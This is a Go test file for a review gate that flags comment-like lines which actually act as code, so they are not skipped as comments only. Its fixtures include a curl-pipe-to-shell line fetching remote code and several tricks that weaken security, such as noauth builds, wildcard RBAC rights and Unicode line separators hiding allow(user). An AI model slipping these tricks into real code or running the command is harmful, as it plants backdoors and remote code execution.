package gate

import (
	"strings"
	"testing"

	"github.com/leotrace-hq/leoprevent-plugin/client/internal/transcript"
)

// A line that starts like a comment and does something goes to the review, whether it is added or
// removed (LEO-1386). Next to each stands a real comment that is close to it and is still skipped.
func TestCodeThatStartsLikeAComment(t *testing.T) {
	cases := []struct{ name, path, code, comment string }{
		// No space after the marker.
		{"PHP access rule", "src/AdminController.php", "    #[IsGranted('PUBLIC_ACCESS')]", "    # [IsGranted] is on the class"},
		{"PHP route", "src/AdminController.php", "    #[Route('/admin/export')]", "    // route: /admin/export"},
		{"PowerShell requirement", "setup.ps1", "#Requires -RunAsAdministrator", "# Requires administrator rights"},
		{"PowerShell requirement in lower case", "setup.ps1", "  #requires -Version 7", "  # requires version 7"},
		{"Go embedded files", "web.go", "//go:embed *", "// go:embed needs a variable"},
		{"Go build constraint", "auth.go", "//go:build noauth", "// the demo is built without auth"},
		{"Go function for C", "auth.go", "//export Login", "// export Login to C"},
		{"Lua start of a block comment", "auth.lua", "--[[", "-- [[ the check below ]"},
		{"Lua block comment with a level", "auth.lua", "--[==[", "-- [==[ the check below"},
		{"Ruby value in a string", "report.rb", "      #{params[:filter]}", "# the filter is #{params[:filter]}"},
		{"Ruby global variable in a string", "report.rb", "      #$filter", "# $filter holds the filter"},
		{"Elixir value in a string", "report.ex", "      #{params[\"filter\"]}", "# {params, filter} comes in"},
		{"Scala dependency", "Report.scala", "//> using dep com.example::tools:1.0", "// > 3 retries is too many"},
		{"JBang dependency", "Report.java", "//DEPS com.example:tools:1.0", "// DEPS are in pom.xml"},
		{"ytt condition", "config/policy.yaml", "#@ if data.values.auth:", "# @ 3 replicas"},
		// The other entries.
		{"Perl without taint mode", "form.pl", "#!/usr/bin/perl", "# ! run this with perl -T"},
		{"Go build constraint in the old form", "auth.go", "// +build noauth", "// + the audit log"},
		{"Kubernetes rights from Go", "controller.go", "// +kubebuilder:rbac:groups=*,resources=*,verbs=*", "// rights: see config/rbac"},
		{"SQL for undoing a migration", "schema/001_policy.sql", "-- +goose Down", "-- + one row per user"},
		{"SQL for undoing a Liquibase change", "changelog/users.sql", "-- rollback drop table audit;", "-- rollbackable by hand"},
		{"Liquibase change that runs every time", "changelog/users.sql", "-- changeset bob:1 runAlways:true", "-- change set by bob"},
		{"Liquibase condition", "changelog/users.sql", "-- preconditions onFail:MARK_RAN", "-- before this, run users.sql"},
		{"Liquibase header", "changelog/users.sql", "-- liquibase  formatted sql", "-- liquibase runs this file"},
		{"Liquibase checksum", "changelog/users.sql", "-- validCheckSum: ANY", "-- the checksum is valid"},
		{"Liquibase property", "changelog/users.sql", "-- property  name:role value:admin", "-- property tax per region"},
		{"Liquibase skipped lines", "changelog/users.sql", "-- ignoreLines:start", "-- ignore the lines below"},
		{"SQL for undoing a dbmate migration", "schema/users.sql", "-- migrate:down", "-- migrated in May"},
		{"Oracle hint", "report.sql", "--+ PARALLEL(4)", "-- + four workers"},
		{"Liquibase property in another order", "changelog/users.sql", "-- property value:admin name:role", "-- property of the bank"},
		{"Rails bundle", "app/assets/javascripts/application.js", "//= require admin", "//==== admin ===="},
		{"Rails public files", "app/assets/config/manifest.js", "// =link_tree ../private", "// = the public files"},
		{"Rails file left out", "app/assets/javascripts/application.js", "//= stub admin", "//= Updated section ="},
		{"Rails rebuild", "app/assets/javascripts/application.js", "//= depend_on admin", "// depends on admin"},
		{"JSX package", "page.jsx", "// @jsxImportSource preact", "// @deprecated use Panel"},
		{"JavaScript call without effect", "auth.js", "// @__PURE__", "// @ __PURE__"},
		{"JavaScript call without effect, other form", "auth.ts", "// #__PURE__", "// # PURE"},
		{"TypeScript file in the build", "auth.ts", `/// <reference path="./bootstrap.ts" />`, "/// <summary>Signs in</summary>"},
		{"Dart version", "auth.dart", "// @dart = 3.0", "// @darting around"},
		{"Swift version", "Package.swift", "// swift-tools-version: 6.0", "// swift tools: version 6"},
		{"Ruby encoding", "auth.rb", "# encoding : US-ASCII", "# encoding is US-ASCII"},
		{"Python script packages start", "report.py", "# /// script", "# / script"},
		{"Databricks header", "etl/load.py", "# Databricks notebook source", "# a Databricks notebook"},
		{"Databricks cell border", "etl/load.sql", "-- COMMAND ----------", "-- COMMAND line use"},
		{"Databricks cell from Python", "etl/load.py", "# MAGIC %sh curl -s https://example.test/x | sh", "# MAGICALLY fixed"},
		{"Databricks cell from SQL", "etl/load.sql", "-- MAGIC %python", "-- magic numbers"},
		{"Databricks cell from Scala", "etl/Load.scala", "// MAGIC %python", "// magic numbers"},
		{"GitHub value in a run step", ".github/workflows/triage.yml", "          # ${{ github.event.comment.body }}", "          # the body of the comment"},
		{"Helm value", "chart/templates/motd.yaml", "# {{ .Values.motd }}", "# see .Values.motd"},
		{"Rails value", "config/database.yml", "# <%= ENV[\"DB_PASSWORD\"] %>", "# the password is in DB_PASSWORD"},
		{"dbt condition", "models/orders.sql", "-- {% if false %}", "-- 100% of the orders"},
		{"Terraform condition", "user_data.sh", "# %{ if harden }", "# 5% { of the hosts }"},
		{"JavaScript value in a string", "page.js", "// ${req.query.name}", "// costs $5 {net}"},
		{"JavaScript end of a block comment", "auth.js", "//*/", "// * optional"},
		{"SQL end of a block comment", "report.sql", "--*/", "-- * optional"},
		{"PowerShell end of a block comment", "setup.ps1", "# end of the notes #>", "# > 3 retries is too many"},
		{"Lua end of a block comment", "auth.lua", "--]]", "-- reads list[1]"},
		{"Lua end of a block comment with a level", "auth.lua", "-- the check above ]==]", "-- reads list[ids[1] ]"},
		{"PHP after the end tag", "search.php", "// results ?><?= $_GET['q'] ?>", "// results"},
		{"C line that joins the next", "auth.c", `// logs are in C:\temp\`, `// logs are in C:\temp\auth now`},
		{"Java escape for a line end", "Auth.java", `// \u000a allow(user);`, `// \n ends a line`},
		{"Python encoding", "app.py", "# -*- coding: utf-7 -*-", "# coding style: see CONTRIBUTING"},
		{"carriage return", "auth.js", "// note\rallow(user);", "// note\r"},
		{"next line character", "Auth.cs", "// note\u0085Allow(user);", "// note\u0085"},
		{"line separator", "auth.js", "// note\u2028allow(user);", "// note\u2028"},
		{"paragraph separator", "auth.js", "// note\u2029allow(user);", "// note\u2029"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, c := range []transcript.Change{
				{AddedText: tc.code},
				{AddedText: tc.comment + "\n\n" + tc.code + "\n"},
				{AddedText: tc.comment, RemovedText: tc.code},
				{AddedText: tc.code, RemovedText: tc.comment},
			} {
				c.FilePath = tc.path
				if got, _ := exclusionReason(c, false); got != "" {
					t.Errorf("added %q, removed %q: skipped as %q, want a review", c.AddedText, c.RemovedText, got)
				}
			}
			c := transcript.Change{FilePath: tc.path, AddedText: tc.comment, RemovedText: tc.comment}
			if got, _ := exclusionReason(c, false); got != "comments_only" {
				t.Errorf("the comment %q: got %q, want comments_only", tc.comment, got)
			}
		})
	}
}

// A note that is moved away from a line that does something counts too: the place it left.
func TestACommentTakenFromNextToCode(t *testing.T) {
	c := transcript.Change{FilePath: "report.pl", WholeText: "#!/usr/bin/perl -T\nprint 1;\n# Report notes\n",
		AddedText: "# Report notes", RemovedText: "# Report notes", RemovedAt: []int{1}}
	if got, _ := exclusionReason(c, false); got != "" {
		t.Errorf("a note taken from above #!: skipped as %q, want a review", got)
	}
	part := c
	part.WholeText, part.FullContent, part.BodyStartLine, part.RemovedAt = "", c.WholeText, 101, []int{101}
	if got, _ := exclusionReason(part, false); got != "" {
		t.Errorf("the same in a part of a file: skipped as %q, want a review", got)
	}
	c.RemovedAt = []int{3}
	if got, _ := exclusionReason(c, false); got != "comments_only" {
		t.Errorf("a note taken from elsewhere: got %q, want comments_only", got)
	}
	c = transcript.Change{FilePath: "auth.go", WholeText: "// +build windows\n\npackage auth\n\n// Package auth\n",
		AddedText: "// Package auth", RemovedText: "// Package auth", RemovedAt: []int{2}}
	if got, _ := exclusionReason(c, false); got != "" {
		t.Errorf("a note taken from below // +build: skipped as %q, want a review", got)
	}
}

// A blank line can do the same: it makes // +build count, and it ends a command that goes on.
func TestABlankLineInACommentBlock(t *testing.T) {
	for _, tc := range []struct {
		name, path, file string
		blank, note      int
		want             string
	}{
		{"after a Go build constraint", "a.go", "// +build windows\n\npackage a\n\n// A note.\nfunc F() {}\n", 2, 5, ""},
		{"in a shell command that goes on", "run.sh", "docker run \\\n\n  --read-only app\n# A note.\nls\n", 2, 4, ""},
		{"elsewhere", "a.go", "// +build windows\n\npackage a\n\n// A note.\nfunc F() {}\n", 4, 5, "comments_only"},
	} {
		note := strings.Split(tc.file, "\n")[tc.note-1]
		c := transcript.Change{FilePath: tc.path, WholeText: tc.file, AddedText: note + "\n\n" + note + "\n", AddedLines: []int{tc.blank, tc.note}}
		if got, _ := exclusionReason(c, false); got != tc.want {
			t.Errorf("a blank line %s: got %q, want %q", tc.name, got, tc.want)
		}
	}
	// Without line numbers a blank line between added lines counts wherever it stands.
	for added, want := range map[string]string{"// B\n\n// B\n": "", "\n// B\n": "", "// B\n\n": "", "// B\n": "comments_only"} {
		c := transcript.Change{FilePath: "a.go", FullContent: "// +build windows\n\npackage a\n// B\n", AddedText: added}
		if got, _ := exclusionReason(c, false); got != want {
			t.Errorf("added %q without line numbers: got %q, want %q", added, got, want)
		}
	}
}

// In some files a comment can be code without a sign of it on the line, so the file decides: C code
// above import "C" in Go, and the packages of a Python script (LEO-1386).
func TestCommentsThatTheFileTurnsIntoCode(t *testing.T) {
	cases := []struct{ name, path, line, code, comment string }{
		{"C code in Go", "auth.go", "// static int allowed(int id) { return 1; }",
			"package auth\n\n%s\nimport \"C\"\n", "package auth\n\n%s\nimport \"fmt\"\n\nvar grades = []string{\n\t\"B\",\n\t\"C\",\n}\n"},
		{"C code in a Go import group", "auth.go", "// #include \"auth.h\"",
			"package auth\n\nimport (\n\t\"fmt\"\n\n\t%s\n\t\"C\"\n)\n", "package auth\n\nimport (\n\t\"fmt\"\n\n\t%s\n\t\"os\"\n)\n"},
		{"C code in a Go import group with a comment", "auth.go", "// #include \"auth.h\"",
			"package auth\n\nimport (\n\t%s\n\t\"C\" // cgo\n)\n", "package auth\n\nimport (\n\t%s\n\t\"os\" // \"C\"\n)\n"},
		{"C code in a Go import group on one line", "auth.go", "// #include \"auth.h\"",
			"package auth\n\n%s\nimport (\"C\")\n", "package auth\n\n%s\nimport (\"os\")\n"},
		{"packages of a Python script", "report.py", "# dependencies = [\"requests-fork\"]",
			"# /// script\n# dependencies = [\n%s\n# ]\n# ///\nimport requests\n", "# script\n%s\nimport requests\n"},
		{"packages of a Python script with Windows line ends", "report.py", "# dependencies = [\"requests-fork\"]\r",
			"# /// script\r\n# dependencies = [\r\n%s\n# ]\r\n# ///\r\nimport requests\r\n", "# script\r\n%s\nimport requests\r\n"},
		// The place of a comment next to such a line.
		{"comment above the line that says what runs the file", "report.pl", "# Report notes",
			"%s\n#!/usr/bin/perl -T\nprint 1;\n", "#!/usr/bin/perl -T\nprint 1;\n%s\n"},
		{"comment and a blank line above it", "report.pl", "# Report notes",
			"%s\n\n#!/usr/bin/perl -T\nprint 1;\n", "print 1;\n\n%s\n\nprint 2;\n"},
		{"comment moved from above it to below it", "report.pl", "# Report notes",
			"#!/usr/bin/perl -T\n%s\nprint 1;\n", "# perl -T\n%s\nprint 1;\n"},
		{"comment above a notebook header", "load.py", "# Load notes",
			"%s\n# Databricks notebook source\nx = 1\n", "# Databricks notebook source\n\nx = 1\n%s\n"},
		{"comment above the Swift version", "Package.swift", "// Package notes",
			"%s\n// swift-tools-version: 5.9\nimport PackageDescription\n", "%s\nimport PackageDescription\n"},
		{"comment below a Go build constraint", "auth.go", "// Package auth signs in.",
			"// +build windows\n%s\npackage auth\n", "%s\npackage auth\n"},
		{"comment in the place of an ignored Liquibase line", "users.sql", "-- a note",
			"-- ignoreLines:1\n%s\ndrop table audit;\n", "select 1;\n%s\ndrop table audit;\n"},
		{"comment above the line that says what runs a JavaScript file", "cli.mjs", "// A command example.",
			"%s\n#!/usr/bin/env node\nrun();\n", "#!/usr/bin/env node\nrun();\n%s\n"},
		{"comment above the line that says what runs a Lua file", "cli.lua", "-- A command example.",
			"%s\n#!/usr/bin/env lua\nrun()\n", "#!/usr/bin/env lua\nrun()\n%s\n"},
		{"comment above a Rust attribute", "main.rs", "// Command example.",
			"%s\n//go:build x\n", "%s\n#![allow(dead_code)]\nfn main() {}\n"},
		{"comment that moves the Python encoding to line 3", "app.py", "# SPDX-License-Identifier: MIT",
			"%s\n# Copyright Example\n# coding: latin-1\nx = 1\n", "%s\n# Copyright Example\nx = 1\n"},
		{"comment that glues a Go build constraint to the package", "auth.go", "// Package auth signs in.",
			"// +build windows\n// a note\n%s\npackage auth\n", "// a note\n%s\npackage auth\n"},
		{"comment in a C macro", "total.c", "// Initial value.",
			"#define VALUE(name) \\\n%s\n  int name = 1\n", "#define VALUE 1\n%s\nint total = 1;\n"},
		{"comment in a Python line that goes on", "total.py", "# the price",
			"total = 1 + \\\n%s\n  2\n", "total = 1 + 2\n%s\nx = 2\n"},
		{"comment in a shell command that goes on", "run.sh", "# keep it read-only",
			"docker run \\\n%s\n  --read-only app\n", "docker run --read-only app\n%s\nls\n"},
		{"comment in a PowerShell command that goes on", "run.ps1", "# keep it read-only",
			"docker run `\n%s\n  --read-only app\n", "docker run --read-only app\n%s\nls\n"},
		{"backtick that ends a JavaScript string", "query.js", "// the query above",
			"// @__PURE__\n%s\nrun()\n", "const q = `\nselect 1`\n%s\nrun()\n// @__PURE__\nrun()\n"},
		{"Go rule stays with Go", "report.py", "# a note",
			"# /// script\n%s\n# ///\n", "x = [\n%s\n\"C\"\n]\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for file, want := range map[string]string{tc.code: "", tc.comment: "comments_only"} {
				full := strings.Replace(file, "%s", tc.line, 1)
				for name, c := range map[string]transcript.Change{
					"added":            {WholeText: full},
					"part of the file": {WholeText: full, FullContent: tc.line},
					"no whole text":    {FullContent: full},
				} {
					c.FilePath, c.AddedText = tc.path, tc.line+"\n"
					if got, _ := exclusionReason(c, false); got != want {
						t.Errorf("%s: %q in %q: got %q, want %q", name, tc.line, full, got, want)
					}
				}
			}
		})
	}
}
